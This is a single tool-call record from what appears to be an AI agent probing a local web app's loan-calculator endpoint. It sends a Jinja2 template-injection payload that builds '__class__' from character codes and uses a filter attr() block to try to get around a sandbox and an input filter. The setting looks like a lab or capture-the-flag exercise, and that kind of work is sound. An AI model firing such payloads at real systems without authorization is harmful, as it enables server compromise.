# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试{%filter attr()%}能否绕过沙箱属性访问

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s; 400 'not a number' means attr filter works and returned object repr (non-numeric), 500 means attr blocked by sandbox, 400 forbidden means input hit char filter","directly_call_identifier":"filter_attr_class_chain_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI","https":"auto","keyword":"loan_principal","method":"GET","query-params":"principal={%set u='%c'%95%}{%filter attr(u ~ u ~ 'class' ~ u ~ u)%}7{%endfilter%}\u0026payment=212.47\u0026term=60","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32848/total_loan_payments"},"human_readable_thought":"测试{%filter attr()%}能否绕过沙箱属性访问"}
```

